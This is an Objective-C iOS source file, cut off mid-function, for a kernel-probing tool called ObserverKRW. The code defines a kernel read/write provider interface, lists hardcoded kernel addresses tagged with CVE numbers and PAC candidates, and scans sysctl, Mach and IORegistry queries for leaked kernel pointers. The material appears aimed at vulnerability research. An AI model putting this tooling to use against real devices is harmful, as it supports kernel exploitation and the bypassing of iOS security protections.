#import <Foundation/Foundation.h>
#import <Metal/Metal.h>
#import <UIKit/UIKit.h>
#import <TargetConditionals.h>
#include <errno.h>
#include <mach/mach.h>
#include <mach/mach_host.h>
#include <mach/task_info.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#if defined(__has_include)
#  if __has_include(<sys/proc_info.h>)
#    include <sys/proc_info.h>
#  elif __has_include(<libproc.h>)
#    include <libproc.h>
#  endif
#else
#  include <sys/proc_info.h>
#endif
#include <sys/stat.h>
#include <sys/sysctl.h>
#include <unistd.h>

#if defined(__APPLE__) && TARGET_OS_IPHONE
#include <mach/vm_map.h>
#include <mach/vm_region.h>

#ifndef KERNEL_RW_MACH_VM_TYPES_DEFINED
#define KERNEL_RW_MACH_VM_TYPES_DEFINED
typedef uint64_t mach_vm_address_t;
typedef uint64_t mach_vm_size_t;
#endif

__attribute__((weak_import))
extern kern_return_t mach_vm_region(
    vm_map_t target_task,
    mach_vm_address_t *address,
    mach_vm_size_t *size,
    vm_region_flavor_t flavor,
    vm_region_info_t info,
    mach_msg_type_number_t *infoCnt,
    mach_port_t *object_name
);
#else
#include <mach/mach_vm.h>
#endif

static inline kern_return_t krw_mach_vm_region(
    vm_map_t target_task,
    mach_vm_address_t *address,
    mach_vm_size_t *size,
    vm_region_flavor_t flavor,
    vm_region_info_t info,
    mach_msg_type_number_t *infoCnt,
    mach_port_t *object_name
) {
#if defined(__APPLE__) && TARGET_OS_IPHONE
    if (mach_vm_region != NULL) {
        return mach_vm_region(target_task, address, size, flavor, info, infoCnt, object_name);
    }
    vm_address_t legacy_addr = (vm_address_t)(*address);
    vm_size_t legacy_size = (vm_size_t)(*size);
    kern_return_t kr = vm_region_64(
        target_task,
        &legacy_addr,
        &legacy_size,
        flavor,
        info,
        infoCnt,
        object_name
    );
    *address = (mach_vm_address_t)legacy_addr;
    *size = (mach_vm_size_t)legacy_size;
    return kr;
#else
    return mach_vm_region(target_task, address, size, flavor, info, infoCnt, object_name);
#endif
}

#pragma clang diagnostic push
#pragma clang diagnostic ignored "-Wnon-modular-include-in-framework-module"
#pragma clang diagnostic ignored "-Wquoted-include-in-framework-header"
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurfaceRef.h>
#import "kernel_rw.h"
#import "PanicPrevention.h"
#pragma clang diagnostic pop

/* Mock krw_provider_t test modu (0 = kapali, 1 = acik) */
#ifndef OBSERVER_MOCK_PROVIDER_ENABLED
#define OBSERVER_MOCK_PROVIDER_ENABLED 0
#endif

/* Salt-okunur IOKit ve IOSurface matris kontrolu (0 = kapali, 1 = acik) */
#ifndef OBSERVER_SURFACE_MATRIX_ENABLED
#define OBSERVER_SURFACE_MATRIX_ENABLED 1
#endif

/* AGX type=1 ve AppleJPEGDriver derin salt-okunur kontrolu (0 = kapali, 1 = acik) */
#ifndef OBSERVER_DEEP_PROBE_ENABLED
#define OBSERVER_DEEP_PROBE_ENABLED 1
#endif

/* Genisletilmis servis/secici taramasi (varsayilan 0: kontrollu calisma icin) */
#ifndef OBSERVER_EXHAUSTIVE_SCAN_ENABLED
#define OBSERVER_EXHAUSTIVE_SCAN_ENABLED 0
#endif

/* Tum IOService taramasi (varsayilan 0: uzun surme ve gurultuyu azaltmak icin) */
#ifndef OBSERVER_FULL_SWEEP_ENABLED
#define OBSERVER_FULL_SWEEP_ENABLED 0
#endif

/* Salt-okunur yuzey + cevre denetimi ve JSON/MD rapor cikti entegrasyonu */
#ifndef OBSERVER_SURFACE_AUDIT_ENABLED
#define OBSERVER_SURFACE_AUDIT_ENABLED 1
#endif

/* Odakli secici (sel 0..64) ve registry fark raporu (0 = kapali, 1 = acik) */
#ifndef OBSERVER_FOCUSED_DIFF_ENABLED
#define OBSERVER_FOCUSED_DIFF_ENABLED 1
#endif

/* Bilgi sorgulari (sysctl, Mach/task/host/vm_region, IORegistry, sifirlama/maskeleme denetimi) */
#ifndef OBSERVER_INFO_QUERY_AUDIT_ENABLED
#define OBSERVER_INFO_QUERY_AUDIT_ENABLED 1
#endif

/* Rapor yazildiginda iOS Paylasim Sayfasini (AirDrop/Files) otomatik ac (1 = acik, 0 = kapali) */
#ifndef OBSERVER_AUTO_PRESENT_SHARE_SHEET
#define OBSERVER_AUTO_PRESENT_SHARE_SHEET 1
#endif

typedef struct {
    const char *tag;
    const char *cve_or_area;
    uint64_t addr;
} observer_addr_candidate_t;

typedef struct {
    const char *variantName;
    uint64_t candidateAddr;
    uint64_t ga;
    uint64_t span;
    bool gaValid;
} candidate_record_t;

static candidate_record_t records[8];
static int recordCount = 0;

static const observer_addr_candidate_t kCandidateAddrs[] = {
    { "COMP_ZLIB_27_2",      "CVE-2026-132470 (UNMAPPED)",  0xFFFFFFF008BCE040ULL },
    { "COMP_ZLIB_27_3",      "CVE-2026-132470 (UNMAPPED)",  0xFFFFFFF008BE52BCULL },
    { "USB_BOS_CAP_27_2",    "CVE-2026-132539 (UNMAPPED)",  0xFFFFFFF009B45DACULL },
    { "USB_BOS_CAP_27_3",    "CVE-2026-132539 (UNMAPPED)",  0xFFFFFFF009B82040ULL },
    { "ANE_STATS_27_0",      "processStatsBuffer (SHAPE)",  0x0000000008D2CDB8ULL },
    { "ANE_STATS_27_2",      "processStatsBuffer (SHAPE)",  0x0000000008CB5C6CULL },
    { "ANE_STATS_27_3",      "processStatsBuffer (SHAPE)",  0x0000000008DC1910ULL },
    { "ANE_STATS_SCALE",     "processStatsBuffer (SHAPE)",  0x0000000008D66290ULL },
    { "ANE_LIVEIN_27_2",     "CVE-2026-113923 (SHAPE)",     0xFFFFFFF008D40108ULL },
    { "ANE_LIVEIN_27_3",     "CVE-2026-113923 (SHAPE)",     0xFFFFFFF008D7CB5CULL },
    { "ANE_LIVEIN_OFF_27_3", "CVE-2026-113923 (SHAPE)",     0xFFFFFFF008D7E820ULL },
    { "PHYS_TO_KV_ENF_1",    "phystokv_reason (UNMAPPED)",  0xFFFFFFF00ADDCE58ULL },
    { "PHYS_TO_KV_ENF_2",    "phystokv_reason (UNMAPPED)",  0xFFFFFFF00ADDCE78ULL },
    { "HID_UC_V44_27_2",     "IOHIDFamily (UNMAPPED)",      0xFFFFFFF00A171D64ULL },
    { "HID_UC_V44_27_3",     "IOHIDFamily (UNMAPPED)",      0xFFFFFFF00A1AFA14ULL },
    { "PAC_CAND_1",          "CVE-2026-113926 (UNMAPPED)",  0xFFFFFFF00AC3E450ULL },
    { "PAC_CAND_2",          "CVE-2026-113926 (UNMAPPED)",  0xFFFFFFF00AE498B0ULL },
    { "PAC_CAND_3",          "CVE-2026-113926 (UNMAPPED)",  0xFFFFFFF00B2DECF8ULL },
    { "PAC_CAND_4",          "CVE-2026-113926 (UNMAPPED)",  0xFFFFFFF00B453434ULL }
};

static io_connect_t gConn = 0;
static io_connect_t gAgxConn = 0;
static uint32_t gCtrlSid = 0;
static uint32_t gF1Sid = 0;
static IOSurfaceRef gSurf = NULL;
static id<MTLDevice> gDev = nil;
static id<MTLCommandQueue> gQueue = nil;
static id<MTLBuffer> gF1Buf = nil;
static id<MTLBuffer> gScratchOutBuf = nil;
static id<MTLComputePipelineState> gRd64Pso = nil;

static uint64_t gAgxVa = 0;
static uint64_t gRawGpuVa = 0;
static uint64_t gAgxSpan = 0;

/* Varyant bazli havuz analizi icin son AGX kelimelerini saklar */
static uint64_t gLastWords[6] = {0};

static const krw_provider_t *gCustomProvider = NULL;
static krw_log_callback_t gKrwLogCb = NULL;
static uint64_t gKernelBase = 0;
static uint64_t gKernelSlide = 0;
static char gLastAuditJsonPath[512] = {0};
static char gLastAuditMdPath[512] = {0};

static bool gMockRuntimeFlag = (OBSERVER_MOCK_PROVIDER_ENABLED != 0);
static const uint64_t kMockKernelBase = 0xFFFFFF8000004000ULL;
static const uint64_t kMockKernelSlide = 0x0000000000000000ULL;

static void observer_log(NSString *fmt, ...);
const char *krw_get_last_audit_json_path(void);
const char *krw_get_last_audit_md_path(void);
void krw_share_last_audit_files(void);

static int mock_provider_init(uint64_t *out_kbase, uint64_t *out_kslide) {
    if (out_kbase) *out_kbase = kMockKernelBase;
    if (out_kslide) *out_kslide = kMockKernelSlide;
    observer_log(@"[MockProvider] init -> KBase=0x%llx KSlide=0x%llx",
                 (unsigned long long)kMockKernelBase,
                 (unsigned long long)kMockKernelSlide);
    return KRW_SUCCESS;
}

static uint64_t mock_provider_kread64(uint64_t kaddr) {
    uint64_t off = (kaddr >= kMockKernelBase) ? (kaddr - kMockKernelBase) : 0;
    uint32_t lo32 = 0x11220000U | (uint32_t)(off & 0xFFFFU);
    uint32_t hi32 = 0xAABB0000U | (uint32_t)((off >> 16) & 0xFFFFU);
    return ((uint64_t)hi32 << 32) | (uint64_t)lo32;
}

static void mock_provider_cleanup(void) {
    observer_log(@"[MockProvider] cleanup cagrildi.");
}

static const krw_provider_t kMockProvider = {
    .init = mock_provider_init,
    .kread64 = mock_provider_kread64,
    .kwrite64 = NULL,
    .cleanup = mock_provider_cleanup
};

static void sync_mock_provider_state(void) {
    if (gMockRuntimeFlag) {
        if (gCustomProvider != &kMockProvider) {
            krw_register_provider(&kMockProvider);
        }
    } else if (gCustomProvider == &kMockProvider) {
        krw_cleanup();
        gCustomProvider = NULL;
    }
}

void krw_set_mock_provider_enabled(bool enabled) {
    gMockRuntimeFlag = enabled;
    sync_mock_provider_state();
    observer_log(@"[MockProvider] calisma zamani bayragi -> %s", enabled ? "ACIK" : "KAPALI");
}

bool krw_is_mock_provider_enabled(void) {
    return gMockRuntimeFlag;
}

void krw_register_provider(const krw_provider_t *provider) {
    gCustomProvider = provider;
}

void krw_set_log_callback(krw_log_callback_t cb) {
    gKrwLogCb = cb;
}

const char *krw_get_last_audit_json_path(void) {
    return gLastAuditJsonPath[0] ? gLastAuditJsonPath : NULL;
}

const char *krw_get_last_audit_md_path(void) {
    return gLastAuditMdPath[0] ? gLastAuditMdPath : NULL;
}

static void observer_log(NSString *fmt, ...) {
    if (!fmt) return;
    va_list args;
    va_start(args, fmt);
    NSString *msg = [[NSString alloc] initWithFormat:fmt arguments:args];
    va_end(args);

    NSLog(@"[ObserverKRW] %@", msg);
    krw_log_callback_t cb = gKrwLogCb;
    if (cb) {
        NSString *tagged = [NSString stringWithFormat:@"[ObserverKRW] %@", msg];
        cb(tagged.UTF8String);
    }
}

/* =========================================================================
 * DOCUMENTS DISA AKTARIM & PAYLASIM YARDIMCISI (Files + UIActivityViewController)
 * ========================================================================= */
static UIViewController *find_topmost_view_controller(void) {
    UIWindow *keyWin = nil;
    for (UIScene *scene in UIApplication.sharedApplication.connectedScenes) {
        if (![scene isKindOfClass:[UIWindowScene class]]) continue;
        UIWindowScene *ws = (UIWindowScene *)scene;
        if (ws.activationState == UISceneActivationStateForegroundActive ||
            ws.activationState == UISceneActivationStateForegroundInactive) {
            for (UIWindow *w in ws.windows) {
                if (w.isKeyWindow) { keyWin = w; break; }
            }
            if (!keyWin && ws.windows.count > 0) keyWin = ws.windows.firstObject;
            if (keyWin) break;
        }
    }
    UIViewController *vc = keyWin.rootViewController;
    while (vc.presentedViewController) {
        vc = vc.presentedViewController;
    }
    return vc;
}

static void ensure_documents_exposed_and_verified(NSString *docDir) {
    if (!docDir.length) return;
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm createDirectoryAtPath:docDir withIntermediateDirectories:YES attributes:nil error:nil];

    NSDictionary *info = NSBundle.mainBundle.infoDictionary;
    BOOL fileSharing = [info[@"UIFileSharingEnabled"] boolValue];
    BOOL openInPlace = [info[@"LSSupportsOpeningDocumentsInPlace"] boolValue];

    NSString *markerPath = [docDir stringByAppendingPathComponent:@"_DOCUMENTS_EXPOSED.txt"];
    NSString *markerText = [NSString stringWithFormat:
        @"ObserverKRW Documents Export Active\n"
        @"UIFileSharingEnabled=%d\n"
        @"LSSupportsOpeningDocumentsInPlace=%d\n"
        @"Path=%@\n",
        fileSharing ? 1 : 0, openInPlace ? 1 : 0, docDir];
    [markerText writeToFile:markerPath atomically:YES encoding:NSUTF8StringEncoding error:nil];

    observer_log(@"[DocumentsExport] dir=%@ UIFileSharingEnabled=%d LSSupportsOpeningDocumentsInPlace=%d",
                 docDir, fileSharing ? 1 : 0, openInPlace ? 1 : 0);
}

void krw_share_last_audit_files(void) {
    NSMutableArray<NSURL *> *items = [NSMutableArray array];
    NSFileManager *fm = [NSFileManager defaultManager];

    if (gLastAuditJsonPath[0]) {
        NSString *jp = [NSString stringWithUTF8String:gLastAuditJsonPath];
        if ([fm fileExistsAtPath:jp]) [items addObject:[NSURL fileURLWithPath:jp]];
    }
    if (gLastAuditMdPath[0]) {
        NSString *mp = [NSString stringWithUTF8String:gLastAuditMdPath];
        if ([fm fileExistsAtPath:mp]) [items addObject:[NSURL fileURLWithPath:mp]];
    }
    if (items.count == 0) {
        observer_log(@"[DocumentsExport] Paylasilacak rapor dosyasi bulunamadi.");
        return;
    }

    dispatch_async(dispatch_get_main_queue(), ^{
        UIViewController *topVC = find_topmost_view_controller();
        if (!topVC) {
            observer_log(@"[DocumentsExport] Aktif UIViewController bulunamadi; dosyalar Documents icinde hazir.");
            return;
        }
        UIActivityViewController *avc = [[UIActivityViewController alloc] initWithActivityItems:items
                                                                          applicationActivities:nil];
        if (avc.popoverPresentationController) {
            avc.popoverPresentationController.sourceView = topVC.view;
            avc.popoverPresentationController.sourceRect = CGRectMake(CGRectGetMidX(topVC.view.bounds),
                                                                      CGRectGetMidY(topVC.view.bounds),
                                                                      1.0, 1.0);
        }
        [topVC presentViewController:avc animated:YES completion:nil];
        observer_log(@"[DocumentsExport] Paylasim sayfasi acildi (%lu dosya).", (unsigned long)items.count);
    });
}

uint64_t krw_get_kernel_base(void) { return gKernelBase; }
uint64_t krw_get_kernel_slide(void) { return gKernelSlide; }
uint64_t krw_get_agx_va(void) { return (gRawGpuVa != 0) ? gRawGpuVa : gAgxVa; }
uint64_t krw_get_agx_span(void) { return gAgxSpan; }

static bool verify_kernel_va_range(uint64_t va) {
    return (va >= 0xFFFFFF8000000000ULL && (va & 0x7ULL) == 0);
}

static uint64_t extract_kva_candidate(uint64_t val) {
    uint64_t untagged = val | 0xFFFF000000000000ULL;
    if ((val & 0xFF00000000000000ULL) != 0 &&
        untagged >= 0xFFFFFF8000000000ULL &&
        untagged < 0xFFFFFFFFFFFF0000ULL &&
        (untagged & 0x7ULL) == 0) {
        return untagged;
    }
    return 0;
}

static const char *classify_non_kva_word(uint64_t val) {
    if (val == 0) return "zero";
    if (val >= 0x100000000ULL && val < 0x2000000000ULL) return "u32_or_gpu_va";
    if (val >= 0x100000000ULL && val < 0x10000000000ULL) return "user_ptr_like";
    if (val <= 0x10000000ULL) return "size_or_flags";
    return "other_64bit";
}

static const char *classify_io_status(kern_return_t kr) {
    if (kr == KERN_SUCCESS) return "CONFIRMED_OPEN";
    if (kr == (kern_return_t)0xe00002bc) return "ENTITLEMENT_GATED";
    if (kr == (kern_return_t)0xe00002c2) return "SHAPE_BAD_ARG";
    if (kr == (kern_return_t)0xe00002be) return "CMD_OR_STATE_GATE";
    if (kr == (kern_return_t)0xe00002c7) return "UNSUPPORTED";
    return "OTHER_ERR";
}

static NSString *cstr_to_nsstring(const char *s) {
    return s ? [NSString stringWithUTF8String:s] : @"UNKNOWN";
}

/* =========================================================================
 * SIFIRLAMA / MASKELEME & BILGI SORGUSU TARAYICISI (CVE-2026-132416 Yuzeyi)
 * - sysctl MIB / isim tabanli sorgular + trailing zero-fill / sentinel / KVA kontrolu
 * - Mach task_info / host_info / mach_port_space_info / vm_region / proc_pidinfo
 * - IORegistry NSData / NSNumber / NSString maskeleme ve sentinel analizi
 * ========================================================================= */
#if OBSERVER_INFO_QUERY_AUDIT_ENABLED

static const uint8_t kCanaryByte = 0xAAU;

typedef struct {
    size_t bufSize;
    size_t returnedLen;
    size_t untouchedCanaryBytes;
    size_t zeroedTailBytes;
    size_t nonZeroPayloadBytes;
    uint64_t firstKvaCand;
    uint64_t maxWord;
    bool allZero;
    bool sentinelMasked;
    const char *sanitizationClass;
} buffer_sanitization_stats_t;

static buffer_sanitization_stats_t analyze_buffer_sanitization(const uint8_t *buf,
                                                               size_t bufSize,
                                                               size_t returnedLen) {
    buffer_sanitization_stats_t st;
    memset(&st, 0, sizeof(st));
    st.bufSize = bufSize;
    st.returnedLen = returnedLen;
    st.sanitizationClass = "NONE";

    if (!buf || bufSize == 0) return st;

    size_t effectiveLen = (returnedLen <= bufSize) ? returnedLen : bufSize;

    for (size_t i = effectiveLen; i < bufSize; i++) {
        if (buf[i] == kCanaryByte) {
            st.untouchedCanaryBytes++;
        } else if (buf[i] == 0x00U) {
            st.zeroedTailBytes++;
        }
    }

    bool anyNonZero = false;
    bool allCanary = true;
    for (size_t i = 0; i < effectiveLen; i++) {
        if (buf[i] != kCanaryByte) allCanary = false;
        if (buf[i] != 0x00U && buf[i] != kCanaryByte) {
            anyNonZero = true;
            st.nonZeroPayloadBytes++;
        }
    }

    for (size_t off = 0; off + sizeof(uint64_t) <= effectiveLen; off += sizeof(uint64_t)) {
        uint64_t w = 0;
        memcpy(&w, buf + off, sizeof(w));
        if (w == 0xAAAAAAAAAAAAAAAAULL) continue;
        if (w > st.maxWord) st.maxWord = w;

        uint64_t kva = extract_kva_candidate(w);
        if (kva != 0 && st.firstKvaCand == 0) {
            st.firstKvaCand = kva;
        }
        if (w == 0xFFFFFFFFFFFFFFFFULL ||
            w == 0xDEADBEEFULL ||
            w == 0x00000000DEAD0000ULL ||
            (w & 0xFFFFFFFF00000000ULL) == 0xFEEDFACE00000000ULL) {
            st.sentinelMasked = true;
        }
    }

    st.allZero = (!anyNonZero && !allCanary && effectiveLen > 0);

    if (st.firstKvaCand != 0) {
        st.sanitizationClass = "POTENTIAL_KVA_CANDIDATE";
    } else if (st.sentinelMasked) {
        st.sanitizationClass = "SENTINEL_OR_ADDRPERM_MASKED";
    } else if (st.allZero) {
        st.sanitizationClass = "BZERO_FULL_ZERO";
    } else if (st.zeroedTailBytes > 0) {
        st.sanitizationClass = "BZERO_PARTIAL_TAIL";
    } else if (allCanary) {
        st.sanitizationClass = "UNTOUCHED_CANARY";
    } else {
        st.sanitizationClass = "NONZERO_SANITIZED_DATA";
    }

    return st;
}

static NSDictionary *probe_single_sysctl_name(NSString *name) {
    const char *cname = name.UTF8String;
    if (!cname) return @{ @"name": @"", @"status": @"INVALID_NAME" };

    size_t reqLen = 0;
    errno = 0;
    int r1 = sysctlbyname(cname, NULL, &reqLen, NULL, 0);
    int e1 = errno;

    if (r1 != 0 && reqLen == 0) {
        const char *cls = (e1 == EPERM || e1 == EACCES) ? "SANDBOX_OR_PERM_GATED"
                        : (e1 == ENOENT) ? "ENOENT_HIDDEN"
                        : "SYSCTL_ERR";
        return @{
            @"name": name,
            @"status": cstr_to_nsstring(cls),
            @"errno": @(e1),
            @"req_len": @0
        };
    }

    size_t allocSz = reqLen + 64;
    if (allocSz < 128) allocSz = 128;
    if (allocSz > (256 * 1024)) allocSz = (256 * 1024);

    uint8_t *buf = malloc(allocSz);
    if (!buf) {
        return @{ @"name": name, @"status": @"ENOMEM", @"errno": @(ENOMEM) };
    }
    memset(buf, kCanaryByte, allocSz);

    size_t outLen = allocSz;
    errno = 0;
    int r2 = sysctlbyname(cname, buf, &outLen, NULL, 0);
    int e2 = errno;

    if (r2 != 0) {
        free(buf);
        const char *cls = (e2 == EPERM || e2 == EACCES) ? "SANDBOX_OR_PERM_GATED"
                        : (e2 == ENOMEM) ? "TRUNCATED_LARGE"
                        : "SYSCTL_READ_ERR";
        return @{
            @"name": name,
            @"status": cstr_to_nsstring(cls),
            @"errno": @(e2),
            @"req_len": @((unsigned long)reqLen)
        };
    }

    buffer_sanitization_stats_t st = analyze_buffer_sanitization(buf, allocSz, outLen);

    NSString *strPreview = @"";
    if (outLen > 0 && outLen <= 128) {
        bool printable = true;
        size_t slen = 0;
        for (size_t i = 0; i < outLen; i++) {
            uint8_t c = buf[i];
            if (c == 0) { slen = i; break; }
            if (c < 0x20 || c > 0x7E) { printable = false; break; }
            slen = i + 1;
        }
        if (printable && slen > 0) {
            strPreview = [[NSString alloc] initWithBytes:buf length:slen encoding:NSUTF8StringEncoding] ?: @"";
        }
    }

    free(buf);

    return @{
        @"name": name,
        @"status": @"READ_OK",
        @"errno": @0,
        @"req_len": @((unsigned long)reqLen),
        @"out_len": @((unsigned long)outLen),
        @"sanitization": cstr_to_nsstring(st.sanitizationClass),
        @"all_zero": @(st.allZero),
        @"zeroed_tail": @((unsigned long)st.zeroedTailBytes),
        @"canary_untouched": @((unsigned long)st.untouchedCanaryBytes),
        @"nonzero_bytes": @((unsigned long)st.nonZeroPayloadBytes),
        @"kva_cand": [NSString stringWithFormat:@"0x%llx", (unsigned long long)st.firstKvaCand],
        @"max_word": [NSString stringWithFormat:@"0x%llx", (unsigned long long)st.maxWord],
        @"str_preview": strPreview
    };
}

static NSArray<NSDictionary *> *scan_all_sysctl_info_queries(void) {
    /*
     * 1) Static baseline sysctl isimleri (kern, vm, hw, net, security, machdep, debug)
     * 2) sysctl.name2oid + sysctl.next OID agaci yuruyusu (tum erisilebilir MIB dugumleri)
     */
    NSMutableOrderedSet<NSString *> *namesToProbe = [NSMutableOrderedSet orderedSetWithArray:@[
        @"kern.ostype",
        @"kern.osrelease",
        @"kern.osrevision",
        @"kern.version",
        @"kern.osversion",
        @"kern.uuid",
        @"kern.boottime",
        @"kern.clockrate",
        @"kern.hostname",
        @"kern.bootargs",
        @"kern.bootsessionuuid",
        @"kern.osproductversion",
        @"kern.osbuild",
        @"kern.proc.all",
        @"kern.proc.pid",
        @"kern.procargs",
        @"kern.procargs2",
        @"kern.ipc.maxsockbuf",
        @"kern.ipc.mbstat",
        @"kern.ipc.nmbclusters",
        @"kern.msgbuf",
        @"kern.kdebug.enable",
        @"kern.development",
        @"kern.secure_kernel",
        @"kern.hv_support",
        @"vm.loadavg",
        @"vm.swapusage",
        @"vm.pagesize",
        @"vm.vm_page_free_target",
        @"vm.compressor_mode",
        @"vm.cs_force_kill",
        @"vm.cs_force_hard",
        @"vm.cs_enforcement_panic",
        @"hw.machine",
        @"hw.model",
        @"hw.ncpu",
        @"hw.activecpu",
        @"hw.physicalcpu",
        @"hw.logicalcpu",
        @"hw.memsize",
        @"hw.usermem",
        @"hw.pagesize",
        @"hw.cpufamily",
        @"hw.cpusubtype",
        @"hw.target",
        @"hw.product",
        @"net.inet.tcp.pcblist",
        @"net.inet.tcp.pcblist_n",
        @"net.inet.tcp.pcblist64",
        @"net.inet.udp.pcblist",
        @"net.inet.udp.pcblist_n",
        @"net.inet.udp.pcblist64",
        @"net.inet.ip.pcblist",
        @"net.inet.raw.pcblist",
        @"net.inet.raw.pcblist_n",
        @"net.inet6.ip6.stats",
        @"net.local.stream.pcblist",
        @"net.local.stream.pcblist_n",
        @"net.local.dgram.pcblist",
        @"net.local.dgram.pcblist_n",
        @"net.routetable",
        @"security.mac.sandbox.sentinel",
        @"security.mac.amfi.force_policy",
        @"machdep.cpu.brand_string",
        @"machdep.ptrauth_enabled",
        @"debug.bpf_bufsize"
    ]];

    /* sysctl.next (CTL_SYSCTL=0, OID_NEXT=2) ile dinamik OID kesfi */
    int mibNext[CTL_MAXNAME + 2];
    mibNext[0] = 0; /* CTL_SYSCTL */
    mibNext[1] = 2; /* next */
    mibNext[2] = 1; /* CTL_KERN ile basla */
    size_t mibLen = 3;

    uint32_t walked = 0;
    const uint32_t maxWalkNodes = 400;

    while (walked < maxWalkNodes) {
        int nextOid[CTL_MAXNAME];
        size_t nextOidLen = sizeof(nextOid);
        if (sysctl(mibNext, (u_int)mibLen, nextOid, &nextOidLen, NULL, 0) != 0) {
            break;
        }
        size_t nextCount = nextOidLen / sizeof(int);
        if (nextCount == 0 || nextCount > CTL_MAXNAME) break;

        /* OID -> isim cevirisi (CTL_SYSCTL=0, OID_NAME=1) */
        int mibName[CTL_MAXNAME + 2];
        mibName[0] = 0;
        mibName[1] = 1;
        memcpy(&mibName[2], nextOid, nextCount * sizeof(int));

        char nameBuf[256] = {0};
        size_t nameBufLen = sizeof(nameBuf);
        if (sysctl(mibName, (u_int)(nextCount + 2), nameBuf, &nameBufLen, NULL, 0) == 0 && nameBuf[0] != '\0') {
            NSString *discovered = [NSString stringWithUTF8String:nameBuf];
            if (discovered.length > 0) {
                [namesToProbe addObject:discovered];
            }
        }

        memcpy(&mibNext[2], nextOid, nextCount * sizeof(int));
        mibLen = nextCount + 2;
        walked++;
    }

    NSMutableArray<NSDictionary *> *results = [NSMutableArray arrayWithCapacity:namesToProbe.count];
    for (NSString *n in namesToProbe) {
        [results addObject:probe_single_sysctl_name(n)];
    }
    return results;
}

static NSArray<NSDictionary *> *scan_mach_and_proc_info_queries(void) {
    NSMutableArray<NSDictionary *> *out = [NSMutableArray array];
    task_t selfTask = mach_task_self();
    host_t selfHost = mach_host_self();
    pid_t selfPid = getpid();

    /* 1. task_info flavor taramasi (1..40) */
    for (task_flavor_t flavor = 1; flavor <= 40; flavor++) {
        uint8_t rawBuf[512];
        memset(rawBuf, kCanaryByte, sizeof(rawBuf));
        mach_msg_type_number_t cnt = (mach_msg_type_number_t)(sizeof(rawBuf) / sizeof(natural_t));
        kern_return_t kr = task_info(selfTask, flavor, (task_info_t)rawBuf, &cnt);
        size_t retBytes = (kr == KERN_SUCCESS) ? ((size_t)cnt * sizeof(natural_t)) : 0;
        buffer_sanitization_stats_t st = analyze_buffer_sanitization(rawBuf, sizeof(rawBuf), retBytes);

        if (kr == KERN_SUCCESS || st.firstKvaCand != 0) {
            [out addObject:@{
                @"api": @"task_info",
                @"flavor": @(flavor),
                @"kr": [NSString stringWithFormat:@"0x%x", kr],
                @"bytes": @((unsigned long)retBytes),
                @"sanitization": cstr_to_nsstring(st.sanitizationClass),
                @"all_zero": @(st.allZero),
                @"zeroed_tail": @((unsigned long)st.zeroedTailBytes),
                @"kva_cand": [NSString stringWithFormat:@"0x%llx", (unsigned long long)st.firstKvaCand],
                @"max_word": [NSString stringWithFormat:@"0x%llx", (unsigned long long)st.maxWord]
            }];
        }
    }

    /* 2. host_info flavor taramasi (1..24) */
    for (host_flavor_t flavor = 1; flavor <= 24; flavor++) {
        uint8_t rawBuf[256];
        memset(rawBuf, kCanaryByte, sizeof(rawBuf));
        mach_msg_type_number_t cnt = (mach_msg_type_number_t)(sizeof(rawBuf) / sizeof(natural_t));
        kern_return_t kr = host_info(selfHost, flavor, (host_info_t)rawBuf, &cnt);
        size_t retBytes = (kr == KERN_SUCCESS) ? ((size_t)cnt * sizeof(natural_t)) : 0;
        buffer_sanitization_stats_t st = analyze_buffer_sanitization(rawBuf, sizeof(rawBuf), retBytes);

        if (kr == KERN_SUCCESS || st.firstKvaCand != 0) {
            [out addObject:@{
                @"api": @"host_info",
                @"flavor": @(flavor),
                @"kr": [NSString stringWithFormat:@"0x%x", kr],
                @"bytes": @((unsigned long)retBytes),
                @"sanitization": cstr_to_nsstring(st.sanitizationClass),
                @"all_zero": @(st.allZero),
                @"zeroed_tail": @((unsigned long)st.zeroedTailBytes),
                @"kva_cand": [NSString stringWithFormat:@"0x%llx", (unsigned long long)st.firstKvaCand],
                @"max_word": [NSString stringWithFormat:@"0x%llx", (unsigned long long)st.maxWord]
            }];
        }
    }

    /* 3. mach_port_space_info (iin_object anahtarli sifreleme / sifirlama kontrolu) */
    {
        ipc_info_space_t spaceInfo;
        ipc_info_name_array_t tableInfo = NULL;
        mach_msg_type_number_t tableCnt = 0;
        ipc_info_tree_name_array_t treeInfo = NULL;
        mach_msg_type_number_t treeCnt = 0;
        memset(&spaceInfo, kCanaryByte, sizeof(spaceInfo));

        kern_return_t kr = mach_port_space_info(selfTask, &spaceInfo, &tableInfo, &tableCnt, &treeInfo, &treeCnt);
        uint64_t firstObj = 0;
        uint64_t kvaCand = 0;
        uint32_t zeroObjs = 0;
        if (kr == KERN_SUCCESS && tableInfo != NULL && tableCnt > 0) {
            for (mach_msg_type_number_t i = 0; i < tableCnt; i++) {
                uint64_t obj = (uint64_t)tableInfo[i].iin_object;
                if (i == 0) firstObj = obj;
                if (obj == 0) zeroObjs++;
                uint64_t c = extract_kva_candidate(obj);
                if (c != 0 && kvaCand == 0) kvaCand = c;
            }
            vm_deallocate(selfTask, (vm_address_t)tableInfo, tableCnt * sizeof(*tableInfo));
        }
        if (treeInfo != NULL && treeCnt > 0) {
            vm_deallocate(selfTask, (vm_address_t)treeInfo, treeCnt * sizeof(*treeInfo));
        }

        [out addObject:@{
            @"api": @"mach_port_space_info",
            @"flavor": @(tableCnt),
            @"kr": [NSString stringWithFormat:@"0x%x", kr],
            @"bytes": @((unsigned long)(tableCnt * sizeof(ipc_info_name_t))),
            @"sanitization": (kvaCand != 0) ? @"POTENTIAL_KVA_CANDIDATE"
                           : (zeroObjs == tableCnt && tableCnt > 0) ? @"BZERO_FULL_ZERO"
                           : @"KEYED_OR_OBFUSCATED_IIN_OBJECT",
            @"all_zero": @(zeroObjs == tableCnt && tableCnt > 0),
            @"zeroed_tail": @(zeroObjs),
            @"kva_cand": [NSString stringWithFormat:@"0x%llx", (unsigned long long)kvaCand],
            @"max_word": [NSString stringWithFormat:@"0x%llx", (unsigned long long)firstObj]
        }];
    }

    /* 4. proc_pidinfo flavor taramasi (PROC_PIDTASKALLINFO vb.) */
    int procFlavors[] = {
        PROC_PIDTASKALLINFO,
        PROC_PIDTBSDINFO,
        PROC_PIDTASKINFO,
        PROC_PIDVNODEPATHINFO,
        PROC_PIDTHREADPATHINFO
    };
    for (size_t i = 0; i < sizeof(procFlavors) / sizeof(procFlavors[0]); i++) {
        int fl = procFlavors[i];
        uint8_t rawBuf[1024];
